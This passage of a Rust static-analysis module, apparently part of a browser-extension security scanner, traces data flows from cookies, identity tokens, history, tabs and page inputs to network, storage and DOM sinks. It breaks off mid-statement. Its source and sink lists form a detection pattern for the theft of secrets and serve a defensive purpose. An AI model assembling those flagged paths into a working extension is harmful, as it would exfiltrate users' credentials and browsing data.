//! Bounded source-to-sink dependencies. The replay IR is data, never JavaScript.
//! An edge describes a possible value dependency, not execution or permission.
use super::*;
use crate::security_analysis::{finding, SecurityFinding};
use sha2::{Digest, Sha256};

pub const MODEL: &str = "owasp-data-flow-v1";
pub const RULES: [&str; 4] = [
    "sensitive_network",
    "sensitive_storage",
    "sensitive_dom",
    "sensitive_page_objects",
];

#[derive(Clone, Default)]
struct ValueFlow {
    ir: Value,
    sources: BTreeSet<String>,
    gaps: BTreeSet<String>,
}
struct Walker<'a, 't, 's> {
    index: &'a Index<'t, 's>,
    budget: usize,
    local_budget: usize,
    limited: bool,
    providers: HashMap<usize, Vec<Node<'t>>>,
    parameters: HashMap<usize, Vec<(usize, usize)>>,
    object_writes: HashSet<usize>,
    main_world_file: bool,
    main_ranges: Vec<std::ops::Range<usize>>,
    enum_values: HashMap<(usize, String), Node<'t>>,
    provider_limits: HashSet<usize>,
    caller_closed: HashMap<usize, bool>,
    injected_parameters: HashSet<usize>,
    source_map: SourceMap,
}
fn children(n: Node<'_>) -> impl Iterator<Item = Node<'_>> {
    (0..n.named_child_count()).filter_map(move |i| n.named_child(i))
}
fn property(n: Node<'_>, source: &str) -> Option<String> {
    routes::property(n, source)
}
fn literal(n: Node<'_>, source: &str) -> Option<String> {
    let raw = text(n, source);
    if n.kind() == "string" && raw.starts_with('"') {
        return serde_json::from_str(raw).ok();
    }
    (n.kind() == "string" && raw.len() > 1 && !raw.contains('\\'))
        .then(|| raw[1..raw.len() - 1].to_string())
}
fn node_ir(n: Node<'_>, op: &str) -> Value {
    json!({"op":op,"range":[n.start_byte(),n.end_byte()]})
}
fn sparse_array(n: Node<'_>) -> bool {
    let mut expect_value = true;
    for i in 0..n.child_count() {
        let child = n.child(i).unwrap();
        if child.kind() == "," {
            if expect_value {
                return true;
            }
            expect_value = true;
        } else if child.is_named() {
            expect_value = false;
        }
    }
    false
}
fn object_key(n: Node<'_>, source: &str) -> Option<String> {
    literal(n, source).or_else(|| {
        (n.kind() == "property_identifier" && !text(n, source).contains('\\'))
            .then(|| text(n, source).into())
    })
}
fn selected_sources(mut ir: &Value, key: &str) -> Option<BTreeSet<String>> {
    for _ in 0..20 {
        if ir["op"] != "alias" {
            break;
        }
        ir = &ir["inputs"][0];
    }
    let selected = if ir["op"] == "object" {
        let i = ir["keys"].as_array()?.iter().position(|k| k == key)?;
        Some(&ir["inputs"][i])
    } else if ir["op"] == "array" {
        key.parse::<usize>()
            .ok()
            .and_then(|i| ir["inputs"].as_array()?.get(i))
    } else {
        None
    }?;
    let mut sources = BTreeSet::new();
    let mut stack = vec![selected];
    let mut nodes = 0;
    while let Some(n) = stack.pop() {
        nodes += 1;
        if nodes > 256 {
            return None;
        }
        if n["op"] == "source" {
            sources.insert(n["kind"].as_str()?.into());
        }
        for child in n["inputs"].as_array().into_iter().flatten() {
            stack.push(child);
        }
    }
    Some(sources)
}
fn builtins(path: &str) -> Option<&'static str> {
    match path {
        "chrome.identity.getAuthToken" | "browser.identity.getAuthToken" => Some("identity_token"),
        "chrome.cookies.get" | "browser.cookies.get" => Some("cookie"),
        "chrome.cookies.getAll" | "browser.cookies.getAll" => Some("cookies"),
        "chrome.history.search"
        | "browser.history.search"
        | "chrome.history.getVisits"
        | "browser.history.getVisits" => Some("history"),
        "chrome.tabs.get" | "browser.tabs.get" => Some("tab"),
        "chrome.tabs.query" | "browser.tabs.query" => Some("tabs"),
        _ => None,
    }
}
impl<'a, 't, 's> Walker<'a, 't, 's> {
    fn parameter_flow(&self, id: usize, mut flow: ValueFlow) -> ValueFlow {
        if self.index.writes.contains(&id) {
            flow.gaps.insert("parameter_has_writes".into());
        }
        if self.object_writes.contains(&id) {
            flow.gaps
                .insert("parameter_object_mutation_or_escape".into());
        }
        if self.index.bindings[id].param.is_some_and(|(owner, _)| {
            !self.index.strict(owner) && self.index.arguments_functions.contains(&owner.id())
        }) {
            flow.gaps
                .insert("mapped_arguments_can_write_parameter".into());
        }
        flow
    }
    // Closed string/number enum initializers emitted by common JS compilers.
    // Reject any alias, export, later write or unknown use of the enum object.
    fn enum_initializer(&mut self, call: Node<'t>) {
        if self.index.direct_dynamic_eval {
            return;
        }
        let Some(f) = field(call, "function").map(unwrap).filter(|n| function(*n)) else {
            return;
        };
        let Some(args) = field(call, "arguments").filter(|a| a.named_child_count() == 1) else {
            return;
        };
        let arg = unwrap(args.named_child(0).unwrap());
        if arg.kind() != "binary_expression"
            || field(arg, "operator").map(|n| text(n, self.index.source)) != Some("||")
        {
            return;
        }
        let (Some(root), Some(initial)) = (field(arg, "left"), field(arg, "right").map(unwrap))
        else {
            return;
        };
        let Some(owner) = self.index.resolve(root) else {
            return;
        };
        if self.index.bindings[owner].value.is_some()
            || initial.kind() != "assignment_expression"
            || field(initial, "left").and_then(|n| self.index.resolve(n)) != Some(owner)
            || !field(initial, "right")
                .is_some_and(|n| n.kind() == "object" && n.named_child_count() == 0)
        {
            return;
        }
        let Some(param) = self
            .parameters
            .get(&f.id())
            .filter(|v| v.len() == 1)
            .map(|v| v[0].0)
        else {
            return;
        };
        let Some(body) = field(f, "body") else {
            return;
        };
        let mut todo = children(body).collect::<Vec<_>>();
        let mut values = HashMap::new();
        let mut allowed = HashSet::new();
        while let Some(n) = todo.pop() {
            if matches!(
                n.kind(),
                "expression_statement" | "sequence_expression" | "parenthesized_expression"
            ) {
                todo.extend(children(n));
                continue;
            }
            if n.kind() == "comment" {
                continue;
            }
            if n.kind() != "assignment_expression" {
                return;
            }
            let (Some(left), Some(value)) = (field(n, "left"), field(n, "right")) else {
                return;
            };
            let Some(reference) =
                field(left, "object").filter(|n| self.index.resolve(*n) == Some(param))
            else {
                return;
            };
            let Some(key) = property(left, self.index.source) else {
                return;
            };
            if matches!(key.as_str(), "__proto__" | "prototype" | "constructor") {
                return;
            }
            if !matches!(
                value.kind(),
                "string" | "number" | "true" | "false" | "null"
            ) || values.insert(key, value).is_some()
            {
                return;
            }
            allowed.insert(reference.id());
            if values.len() > 32 {
                return;
            }
        }
        if values.is_empty() {
            return;
        }
        let index = self.index;
        let references = |id: usize| index.resolved_references().get(&id).into_iter().flatten();
        if references(param).any(|n| !allowed.contains(&n.id())) {
            return;
        }
        let mut count = 0;
        for r in references(owner) {
            count += 1;
            if count > 4000 {
                return;
            }
            if r.id() == root.id() || field(initial, "left") == Some(*r) {
                continue;
            }
            let Some(member) = r.parent().filter(|m| {
                field(*m, "object") == Some(*r) && property(*m, self.index.source).is_some()
            }) else {
                return;
            };
            if r.start_byte() < call.end_byte()
                || member.parent().is_some_and(|p| {
                    field(p, "left") == Some(member)
                        || matches!(p.kind(), "update_expression")
                        || p.kind() == "unary_expression"
                            && text(p, self.index.source).starts_with("delete")
                })
            {
                return;
            }
        }
        // Initialization itself must be an unconditional statement in its
        // function/program body, rather than a conditional branch or loop.
        let mut statement = call;
        while let Some(p) = statement.parent() {
            if matches!(
                p.kind(),
                "parenthesized_expression"
                    | "unary_expression"
                    | "sequence_expression"
                    | "expression_statement"
            ) {
                statement = p;
            } else {
                break;
            }
        }
        let container = enclosing(call);
        if statement.parent()
            != field(container, "body").or((container.kind() == "program").then_some(container))
        {
            return;
        }
        for (key, value) in values {
            self.enum_values.insert((owner, key), value);
        }
    }
    fn stable(&self, id: usize) -> bool {
        !self.index.writes.contains(&id)
            && (self.index.bindings[id].immutable || !self.index.direct_dynamic_eval)
    }
    fn path(&self, n: Node<'t>, depth: usize) -> Option<String> {
        if depth > 12 {
            return None;
        }
        let n = unwrap(n);
        if n.kind() == "identifier" {
            if let Some(id) = self.index.resolve(n) {
                let b = &self.index.bindings[id];
                if !self.stable(id) || b.projection.is_some() {
                    return None;
                }
                return self.path(b.value?, depth + 1);
            }
            return Some(text(n, self.index.source).into());
        }
        let p = property(n, self.index.source)?;
        let base = self.path(field(n, "object")?, depth + 1)?;
        Some(
            format!("{base}.{p}")
                .trim_start_matches("globalThis.")
                .trim_start_matches("self.")
                .trim_start_matches("window.")
                .to_string(),
        )
    }
    fn function(&self, n: Node<'t>, depth: usize) -> Option<Node<'t>> {
        if depth > 8 {
            return None;
        }
        let n = unwrap(n);
        if function(n) {
            return Some(n);
        }
        if n.kind() == "identifier" {
            let id = self.index.resolve(n)?;
            let b = &self.index.bindings[id];
            if self.stable(id) {
                return self.function(b.value?, depth + 1);
            }
        }
        None
    }
    fn mark_object(&mut self, mut n: Node<'t>) {
        for _ in 0..12 {
            while let Some(object) = field(n, "object") {
                n = object;
            }
            let Some(id) = self.index.resolve(n) else {
                return;
            };
            self.object_writes.insert(id);
            let Some(value) = self.index.bindings[id].value else {
                return;
            };
            if value.kind() != "identifier" {
                return;
            }
            n = value;
        }
    }
    fn dom(&self, n: Node<'t>, depth: usize) -> bool {
        if depth > 10 {
            return false;
        }
        if let Some(p) = self.path(n, 0) {
            return matches!(
                p.as_str(),
                "document.body" | "document.head" | "document.documentElement"
            );
        }
        let n = unwrap(n);
        if n.kind() == "identifier" {
            return self
                .index
                .resolve(n)
                .and_then(|i| {
                    let b = &self.index.bindings[i];
                    self.stable(i).then_some(b.value).flatten()
                })
                .is_some_and(|v| self.dom(v, depth + 1));
        }
        if n.kind() == "call_expression" {
            return field(n, "function")
                .and_then(|c| self.path(c, 0))
                .is_some_and(|p| {
                    matches!(
                        p.as_str(),
                        "document.querySelector" | "document.getElementById"
                    )
                });
        }
        false
    }
    fn source(&self, n: Node<'t>, kind: &str, shape: &str) -> ValueFlow {
        if !matches!(kind, "document_cookie" | "page_location" | "page_input")
            && (self.main_world_file
                || self.main_ranges.iter().any(|r| r.contains(&n.start_byte())))
        {
            return ValueFlow {
                ir: node_ir(n, "unknown"),
                gaps: BTreeSet::from(["privileged_source_api_in_page_world".into()]),
                ..Default::default()
            };
        }
        let mut ir = node_ir(n, "source");
        ir["kind"] = json!(kind);
        ir["shape"] = json!(shape);
        ValueFlow {
            ir,
            sources: BTreeSet::from([kind.into()]),
            gaps: BTreeSet::new(),
        }
    }
    fn callback_source(
        &self,
        n: Node<'t>,
        function: Node<'t>,
        position: usize,
    ) -> Option<ValueFlow> {
        if position != 0 {
            return None;
        }
        let arguments = function.parent()?;
        if arguments.kind() != "arguments" {
            return None;
        }
        let call = arguments.parent()?;
        let callee = field(call, "function")?;
        let path = self.path(callee, 0)?;
        let (kind, shape) = if let Some(kind) = builtins(&path) {
            if arguments.named_child(arguments.named_child_count().checked_sub(1)?)
                != Some(function)
                || arguments.named_child_count() < if kind == "identity_token" { 1 } else { 2 }
            {
                return None;
            }
            (
                kind,
                if kind == "identity_token" {
                    "token_string"
                } else {
                    kind
                },
            )
        } else if property(callee, self.index.source).as_deref() == Some("then")
            && arguments.named_child(0) == Some(function)
        {
            let original = field(callee, "object")?;
            let api = self.path(field(original, "function")?, 0)?;
            let kind = builtins(&api)?;
            (
                kind,
                if kind == "identity_token" {
                    "token_result"
                } else {
                    kind
                },
            )
        } else {
            return None;
        };
        let mut flow = self.source(n, kind, shape);
        flow.ir["provider_range"] = json!([call.start_byte(), call.end_byte()]);
        Some(flow)
    }
    fn combine(&mut self, n: Node<'t>, op: &str, inputs: Vec<ValueFlow>) -> ValueFlow {
        let mut out = ValueFlow {
            ir: node_ir(n, op),
            ..Default::default()
        };
        for input in &inputs {
            out.sources.extend(input.sources.clone());
            out.gaps.extend(input.gaps.clone());
        }
        out.ir["inputs"] = json!(inputs.into_iter().map(|v| v.ir).collect::<Vec<_>>());
        out
    }
    fn trace(
        &mut self,
        n: Node<'t>,
        depth: usize,
        active: &mut HashSet<usize>,
        params: &HashMap<usize, ValueFlow>,
    ) -> ValueFlow {
        if depth > 16 || self.budget == 0 || self.local_budget == 0 || !active.insert(n.id()) {
            self.limited |= depth > 16 || self.budget == 0 || self.local_budget == 0;
            return ValueFlow {
                ir: node_ir(n, "unknown"),
                gaps: BTreeSet::from(["trace_limit_or_cycle".into()]),
                ..Default::default()
            };
        }
        let active_id = n.id();
        self.budget -= 1;
        self.local_budget -= 1;
        let n = unwrap(n);
        let out = self.trace_inner(n, depth, active, params);
        active.remove(&active_id);
        out
    }
    fn trace_inner(
        &mut self,
        n: Node<'t>,
        depth: usize,
        active: &mut HashSet<usize>,
        params: &HashMap<usize, ValueFlow>,
    ) -> ValueFlow {
        if let Some(p) = self.path(n, 0) {
            if p == "document.cookie" {
                return self.source(n, "document_cookie", "cookie_string");
            }
            if matches!(p.as_str(), "location.href" | "location.search") {
                return self.source(n, "page_location", "url");
            }
        }
        if n.kind() == "identifier" || n.kind() == "shorthand_property_identifier" {
            if let Some(id) = self.index.resolve(n) {
                if let Some(flow) = params.get(&id) {
                    let mut out = flow.clone();
                    out.ir = json!({"op":"alias","range":[n.start_byte(),n.end_byte()],"inputs":[out.ir]});
                    return self.parameter_flow(id, out);
                }
                let b = &self.index.bindings[id];
                if let Some((f, p)) = b.param {
                    if let Some(flow) = self.callback_source(n, f, p) {
                        return self.parameter_flow(id, flow);
                    }
                    let providers = self.providers.get(&id).cloned().unwrap_or_default();
                    if !providers.is_empty() {
                        let inputs = providers
                            .into_iter()
                            .map(|v| self.trace(v, depth + 1, active, params))
                            .collect();
                        let mut out = self.combine(n, "alternatives", inputs);
                        if self.provider_limits.contains(&id) {
                            out.gaps.insert("parameter_provider_limit".into());
                            self.limited = true;
                        }
                        // Finding some direct calls does not establish that a
                        // callback or exported function has no other callers.
                        let closed = *self.caller_closed.entry(f.id()).or_insert_with(|| {
                            self.index.callers(f, &self.source_map).blockers.is_empty()
                        });
                        if !closed && !self.injected_parameters.contains(&id) {
                            out.gaps.insert("parameter_callers_not_closed".into());
                        }
                        return self.parameter_flow(id, out);
                    }
                }
                if let Some(v) = b.value {
                    if v.start_byte() < n.start_byte() && !function(v) {
                        let mut out = self.trace(v, depth + 1, active, params);
                        if !self.stable(id) {
                            out.gaps.insert("binding_has_writes".into());
                        }
                        if self.object_writes.contains(&id) {
                            out.gaps.insert("object_mutation_or_escape".into());
                        }
                        if let Some(p) = &b.projection {
                            if let Some(sources) = selected_sources(&out.ir, p) {
                                out.sources = sources;
                            }
                            out.ir = json!({"op":"property","range":[n.start_byte(),n.end_byte()],"key":p,"inputs":[out.ir]});
                        }
                        out.ir = json!({"op":"alias","range":[n.start_byte(),n.end_byte()],"inputs":[out.ir]});
                        return out;
                    }
                }
            }
            return ValueFlow {
                ir: node_ir(n, "unknown"),
                gaps: BTreeSet::from(["unresolved_binding_or_parameter".into()]),
                ..Default::default()
            };
        }
        if n.kind() == "await_expression" {
            if let Some(call) = n.named_child(0) {
                if let Some(kind) = field(call, "function")
                    .and_then(|c| self.path(c, 0))
                    .as_deref()
                    .and_then(builtins)
                {
                    return self.source(
                        n,
                        kind,
                        if kind == "identity_token" {
                            "token_result"
                        } else {
                            kind
                        },
                    );
                }
            }
        }
        if let Some(p) = property(n, self.index.source) {
            if let Some(owner) = field(n, "object").and_then(|o| self.index.resolve(o)) {
                if let Some(value) = self.enum_values.get(&(owner, p.clone())).copied() {
                    let value = self.trace(value, depth + 1, active, params);
                    return self.combine(n, "alias", vec![value]);
                }
            }
            if p == "value" && field(n, "object").is_some_and(|o| self.dom(o, 0)) {
                return self.source(n, "page_input", "text");
            }
            if let Some(object) = field(n, "object") {
                let mut input = self.trace(object, depth + 1, active, params);
                if let Some(sources) = selected_sources(&input.ir, &p) {
                    input.sources = sources;
                }
                let mut out = self.combine(n, "property", vec![input]);
                out.ir["key"] = json!(p);
                return out;
            }
        }
        if let Some(s) = literal(n, self.index.source) {
            let mut ir = node_ir(n, "literal");
            if s.len() > 2048 {
                return ValueFlow {
                    ir: node_ir(n, "unknown"),
                    gaps: BTreeSet::from(["literal_size_limit".into()]),
                    ..Default::default()
                };
            }
            ir["value"] = json!(s);
            return ValueFlow {
                ir,
                ..Default::default()
            };
        }
        if matches!(n.kind(), "number" | "true" | "false" | "null") {
            let mut ir = node_ir(n, "literal");
            ir["value"] = serde_json::from_str(text(n, self.index.source)).unwrap_or(Value::Null);
            return ValueFlow {
                ir,
                ..Default::default()
            };
        }
        if n.kind() == "object" {
            let mut keys = vec![];
            let mut inputs = vec![];
            let mut computed = vec![];
            let mut gap = false;
            for pair in children(n).take(16) {
                if pair.kind() == "shorthand_property_identifier" {
                    let key = text(pair, self.index.source).to_string();
                    let value = self.trace(pair, depth + 1, active, params);
                    if let Some(index) = keys.iter().position(|k| k == &key) {
                        inputs[index] = value;
                    } else {
                        keys.push(key);
                        inputs.push(value);
                    }
                    continue;
                }
                if pair.kind() == "comment" {
                    continue;
                }
                let key_node = field(pair, "key");
                if let (Some(key), Some(value)) = (key_node, field(pair, "value")) {
                    if key.kind() == "computed_property_name" && key.named_child_count() == 1 {
                        computed.push((
                            self.trace(key.named_child(0).unwrap(), depth + 1, active, params),
                            self.trace(value, depth + 1, active, params),
                        ));
                        continue;
                    }
                }
                let key = key_node.and_then(|k| object_key(k, self.index.source));
                if let (Some(k), Some(v)) = (key, field(pair, "value")) {
                    let value = self.trace(v, depth + 1, active, params);
                    if let Some(index) = keys.iter().position(|key| key == &k) {
                        inputs[index] = value;
                    } else {
                        keys.push(k);
                        inputs.push(value);
                    }
                } else {
                    gap = true;
                }
            }
            // A mixed layout must preserve source order and overwrite rules.
            // Keep it open until those rules can be represented losslessly.
            if !computed.is_empty() && !keys.is_empty() {
                gap = true;
            }
            let dynamic = !computed.is_empty() && keys.is_empty();
            if dynamic {
                inputs = computed.into_iter().flat_map(|(k, v)| [k, v]).collect();
            } else {
                inputs.extend(computed.into_iter().flat_map(|(k, v)| [k, v]));
            }
            let mut out = self.combine(
                n,
                if dynamic { "computed_object" } else { "object" },
                inputs,
            );
            out.ir["keys"] = json!(keys);
            if gap || n.named_child_count() > 16 {
                out.gaps.insert("object_spread_accessor_or_size".into());
            }
            return out;
        }
        if n.kind() == "array" {
            let inputs = children(n)
                .take(16)
                .map(|v| self.trace(v, depth + 1, active, params))
                .collect();
            let mut out = self.combine(n, "array", inputs);
            if sparse_array(n) {
                out.gaps.insert("sparse_array".into());
            }
            if n.named_child_count() > 16 {
                out.gaps.insert("array_size_limit".into());
            }
            return out;
        }
        if n.kind() == "binary_expression"
            && field(n, "operator").is_some_and(|o| text(o, self.index.source) == "+")
        {
            let inputs = [field(n, "left"), field(n, "right")]
                .into_iter()
                .flatten()
                .map(|v| self.trace(v, depth + 1, active, params))
                .collect();
            return self.combine(n, "concat", inputs);
        }
        if n.kind() == "sequence_expression" {
            if let Some(last) = n.named_child(n.named_child_count().saturating_sub(1)) {
                let value = self.trace(last, depth + 1, active, params);
                return self.combine(n, "alias", vec![value]);
            }
        }
        if n.kind() == "template_string" {
            let mut inputs = vec![];
            for part in children(n) {
                if part.kind() == "string_fragment" && !text(part, self.index.source).contains('\\')
                {
                    let mut ir = node_ir(part, "literal");
                    ir["value"] = json!(text(part, self.index.source));
                    inputs.push(ValueFlow {
                        ir,
                        ..Default::default()
                    });
                } else if part.kind() == "template_substitution" {
                    if let Some(value) = part.named_child(0) {
                        inputs.push(self.trace(value, depth + 1, active, params));
                    }
                } else {
                    inputs.push(self.trace(part, depth + 1, active, params));
                }
            }
            return self.combine(n, "template", inputs);
        }
        if n.kind() == "ternary_expression" {
            let inputs = [field(n, "consequence"), field(n, "alternative")]
                .into_iter()
                .flatten()
                .map(|v| self.trace(v, depth + 1, active, params))
                .collect();
            return self.combine(n, "alternatives", inputs);
        }
        if n.kind() == "binary_expression" {
            let operator = field(n, "operator")
                .map(|n| text(n, self.index.source))
                .unwrap_or("");
            if ["||", "&&", "??"].contains(&operator) {
                let inputs = [field(n, "left"), field(n, "right")]
                    .into_iter()
                    .flatten()
                    .map(|v| self.trace(v, depth + 1, active, params))
                    .collect();
                return self.combine(n, "alternatives", inputs);
            }
            if [
                "==", "===", "!=", "!==", "<", ">", "<=", ">=", "-", "*", "/", "%", "|", "&", "^",
                "<<", ">>", ">>>",
            ]
            .contains(&operator)
            {
                let inputs = [field(n, "left"), field(n, "right")]
                    .into_iter()
                    .flatten()
                    .map(|v| self.trace(v, depth + 1, active, params))
                    .collect();
                let mut result = self.combine(n, "binary", inputs);
                result.ir["operator"] = json!(operator);
                return result;
            }
        }
        if n.kind() == "unary_expression" {
            let operator = field(n, "operator")
                .map(|n| text(n, self.index.source))
                .unwrap_or("");
            if ["!", "+", "-", "~", "typeof", "void"].contains(&operator) {
                if let Some(value) = field(n, "argument").or_else(|| n.named_child(0)) {
                    let value = self.trace(value, depth + 1, active, params);
                    let mut result = self.combine(n, "unary", vec![value]);
                    result.ir["operator"] = json!(operator);
                    return result;
                }
            }
        }
        if n.kind() == "call_expression" {
            if let (Some(callee), Some(args)) = (field(n, "function"), field(n, "arguments")) {
                let path = self.path(callee, 0).unwrap_or_default();
                if matches!(
                    path.as_str(),
                    "JSON.stringify"
                        | "encodeURIComponent"
                        | "encodeURI"
                        | "document.createTextNode"
                ) && args.named_child_count() == 1
                {
                    let input = self.trace(args.named_child(0).unwrap(), depth + 1, active, params);
                    let mut out = self.combine(
                        n,
                        match path.as_str() {
                            "JSON.stringify" => "json",
                            "document.createTextNode" => "text_node",
                            _ => "encode",
                        },
                        vec![input],
                    );
                    if path == "encodeURI" || path == "encodeURIComponent" {
                        out.ir["mode"] = json!(path);
                    }
                    return out;
                }
                if let Some(f) = self.function(callee, 0) {
                    if let Some(body) = field(f, "body") {
                        let returned = if body.kind() != "statement_block" {
                            Some(body)
                        } else {
                            (body.named_child_count() == 1)
                                .then(|| body.named_child(0))
                                .flatten()
                                .filter(|s| s.kind() == "return_statement")
                                .and_then(|s| s.named_child(0))
                        };
                        if let Some(returned) = returned {
                            let mut substitution = params.clone();
                            for (i, position) in
                                self.parameters.get(&f.id()).cloned().unwrap_or_default()
                            {
                                if let Some(arg) = args.named_child(position) {
                                    substitution
                                        .insert(i, self.trace(arg, depth + 1, active, params));
                                }
                            }
                            let flow = self.trace(returned, depth + 1, active, &substitution);
                            return self.combine(n, "alias", vec![flow]);
                        }
                    }
                }
            }
        }
        // Keep unknown transformations visible without inventing their return.
        let inputs = children(n)
            .filter(|c| !function(*c))
            .take(12)
            .map(|v| self.trace(v, depth + 1, active, params))
            .collect();
        let mut out = self.combine(n, "unknown", inputs);
        out.gaps.insert(format!("unsupported_{}", n.kind()));
        out
    }
}

impl<'t, 's> Index<'t, 's> {
    pub fn owasp_data_flows(
        &self,
        path: &str,
        content: bool,
        main_world: bool,
    ) -> (Vec<SecurityFinding>, Value) {
        let source_hash = format!("{:x}", Sha256::digest(self.source.as_bytes()));
        let mut parameters = HashMap::<usize, Vec<(usize, usize)>>::new();
        for (i, b) in self.bindings.iter().enumerate() {
            if let Some((f, p)) = b.param {
                parameters.entry(f.id()).or_default().push((i, p));
            }
        }
        let mut walker = Walker {
            index: self,
            budget: 12_000,
            local_budget: 128,
            limited: self.truncated,
            providers: HashMap::new(),
            parameters,
            object_writes: HashSet::new(),
            main_world_file: main_world,
            main_ranges: vec![],
            enum_values: HashMap::new(),
            provider_limits: HashSet::new(),
            caller_closed: HashMap::new(),
            injected_parameters: HashSet::new(),
            source_map: SourceMap::new(self.source),
        };
        let mut nodes = vec![];
        let mut stack = vec![self.root];
        let mut visited = 0;
        let mut main_functions = vec![];
        while let Some(n) = stack.pop() {
            visited += 1;
            if visited > 2_000_000 {
                walker.limited = true;
                break;
            }
            if matches!(
                n.kind(),
                "call_expression" | "new_expression" | "assignment_expression"
            ) {
                nodes.push(n);
            }
            for c in children(n) {
                stack.push(c);
            }
        }
        nodes.sort_by_key(Node::start_byte);
        for node in nodes
            .iter()
            .copied()
            .filter(|n| n.kind() == "call_expression")
        {
            walker.enum_initializer(node);
        }
        for node in &nodes {
            if node.kind() == "assignment_expression" {
                if let Some(left) = field(*node, "left") {
                    if field(left, "object").is_some() {
                        walker.mark_object(left);
                    }
                }
            }
            if node.kind() == "call_expression" {
                if let Some(callee) = field(*node, "function") {
                    let api = walker.path(callee, 0).unwrap_or_default();
                    let safe = matches!(
                        api.as_str(),
                        "JSON.stringify"
                            | "encodeURI"
                            | "encodeURIComponent"
                            | "fetch"
                            | "postMessage"
                            | "navigator.sendBeacon"
                            | "localStorage.setItem"
                            | "sessionStorage.setItem"
                    ) || api.starts_with("chrome.")
                        || api.starts_with("browser.");
                    if api == "Object.assign" {
                        if let Some(first) =
                            field(*node, "arguments").and_then(|a| a.named_child(0))
                        {
                            walker.mark_object(first);
                        }
                    }
                    if !safe && walker.function(callee, 0).is_none() {
                        if let Some(owner) = field(callee, "object") {
                            walker.mark_object(owner);
                        }
                        if let Some(args) = field(*node, "arguments") {
                            for arg in children(args).filter(|n| n.kind() == "identifier") {
                                walker.mark_object(arg);
                            }
                        }
                    }
                }
            }
        }
        for call in nodes
            .iter()
            .copied()
            .filter(|n| n.kind() == "call_expression")
        {
            let (Some(callee), Some(args)) = (field(call, "function"), field(call, "arguments"))
            else {
                continue;
            };
            if let Some(f) = walker.function(callee, 0) {
                for (i, p) in walker.parameters.get(&f.id()).cloned().unwrap_or_default() {
                    if let Some(arg) = args.named_child(p) {
                        let v = walker.providers.entry(i).or_default();
                        if v.len() < 16 {
                            v.push(arg);
                        } else {
                            walker.provider_limits.insert(i);
                        }
                    }
                }
            }
            if walker.path(callee, 0).is_some_and(|p| {
                matches!(
                    p.as_str(),
                    "chrome.scripting.executeScript" | "browser.scripting.executeScript"
                )
            }) {
                if let Some(options) = args.named_child(0).filter(|o| o.kind() == "object") {
                    let pairs = children(options)
                        .filter(|p| p.kind() == "pair")
                        .collect::<Vec<_>>();
                    let safe_layout = children(options)
                        .all(|p| matches!(p.kind(), "pair" | "comment"))
                        && ["world", "func", "args"].iter().all(|key| {
                            pairs
                                .iter()
                                .filter(|p| {
                                    field(**p, "key").is_some_and(|k| {
                                        text(k, self.source).trim_matches(['\'', '"']) == *key
                                    })
                                })
                                .count()
                                <= 1
                        });
                    if !safe_layout {
                        continue;
                    }
                    let main = pairs.iter().any(|p| {
                        field(*p, "key").is_some_and(|k| {
                            text(k, self.source).trim_matches(['\'', '"']) == "world"
                        }) && field(*p, "value")
                            .and_then(|v| literal(v, self.source))
                            .as_deref()
                            == Some("MAIN")
                    });
                    if main {
                        let injected = pairs
                            .iter()
                            .find(|p| {
                                field(**p, "key").is_some_and(|k| {
                                    text(k, self.source).trim_matches(['\'', '"']) == "args"
                                })
                            })
                            .and_then(|p| field(*p, "value"))
                            .filter(|a| {
                                a.kind() == "array"
                                    && !sparse_array(*a)
                                    && !children(*a).any(|c| c.kind() == "spread_element")
                            });
                        for p in pairs {
                            if field(p, "key").is_some_and(|k| {
                                text(k, self.source).trim_matches(['\'', '"']) == "func"
                            }) {
                                if let Some(f) =
                                    field(p, "value").and_then(|v| walker.function(v, 0))
                                {
                                    main_functions.push(f.byte_range());
                                    if let Some(args) = injected {
                                        for (id, position) in walker
                                            .parameters
                                            .get(&f.id())
                                            .cloned()
                                            .unwrap_or_default()
                                        {
                                            if let Some(value) = args.named_child(position) {
                                                walker.providers.entry(id).or_default().push(value);
                                                walker.injected_parameters.insert(id);
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
        walker.main_ranges = main_functions.clone();
        let mut findings = vec![];
        let mut checked = HashMap::<&str, usize>::new();
        let mut unknown = HashMap::<&str, usize>::new();
        let mut matched = HashMap::<&str, usize>::new();
        let mut retained = HashMap::<&str, usize>::new();
        let mut page_readable = HashMap::<&str, usize>::new();
        let mut input_audit = vec![];
        for node in nodes {
            let in_main = main_world
                || main_functions
                    .iter()
                    .any(|r| r.contains(&node.start_byte()));
            let mut sinks = vec![];
            if node.kind() == "assignment_expression" {
                if let (Some(left), Some(right)) = (field(node, "left"), field(node, "right")) {
                    if let (Some(receiver), Some(p)) =
                        (field(left, "object"), property(left, self.source))
                    {
                        if (content || in_main)
                            && walker.dom(receiver, 0)
                            && matches!(
                                p.as_str(),
                                "textContent" | "innerText" | "innerHTML" | "outerHTML" | "value"
                            )
                        {
                            sinks.push((RULES[2], "dom_property", right, json!({"property":p})));
                        }
                        if in_main
                            && walker.path(receiver, 0).is_some_and(|v| {
                                matches!(v.as_str(), "window" | "globalThis" | "self")
                            })
                        {
                            sinks.push((RULES[3], "page_property", right, json!({"property":p})));
                        }
                    }
                }
            } else if let (Some(callee), Some(args)) = (
                field(node, "function").or_else(|| field(node, "constructor")),
                field(node, "arguments"),
            ) {
                let api = walker.path(callee, 0).unwrap_or_default();
                let method = property(callee, self.source).unwrap_or_default();
                if matches!(
                    api.as_str(),
                    "fetch" | "navigator.sendBeacon" | "WebSocket" | "EventSource"
                ) {
                    if let Some(url) = args.named_child(0) {
                        sinks.push((RULES[0], "request_url", url, json!({"api":api})));
                    }
                    if api == "navigator.sendBeacon" {
                        if let Some(data) = args.named_child(1) {
                            sinks.push((
                                RULES[0],
                                "request_body",
                                data,
                                json!({"method":"POST","api":api}),
                            ));
                        }
                    }
                    if api == "fetch" {
                        if let Some(options) = args.named_child(1) {
                            if options.kind() == "object"
                                && children(options).all(|p| {
                                    p.kind() == "comment"
                                        || p.kind() == "pair"
                                            && field(p, "key")
                                                .and_then(|k| object_key(k, self.source))
                                                .is_some()
                                })
                            {
                                let pairs = children(options)
                                    .filter(|p| p.kind() == "pair")
                                    .collect::<Vec<_>>();
                                let entry = |name: &str| {
                                    pairs
                                        .iter()
                                        .rev()
                                        .find(|p| {
                                            field(**p, "key")
                                                .and_then(|k| object_key(k, self.source))
                                                .as_deref()
                                                == Some(name)
                                        })
                                        .and_then(|p| field(*p, "value"))
                                };
                                let method = entry("method")
                                    .and_then(|v| literal(v, self.source))
                                    .unwrap_or_else(|| "GET".into());
                                for name in ["body", "headers"] {
                                    if let Some(value) = entry(name) {
                                        sinks.push((
                                            RULES[0],
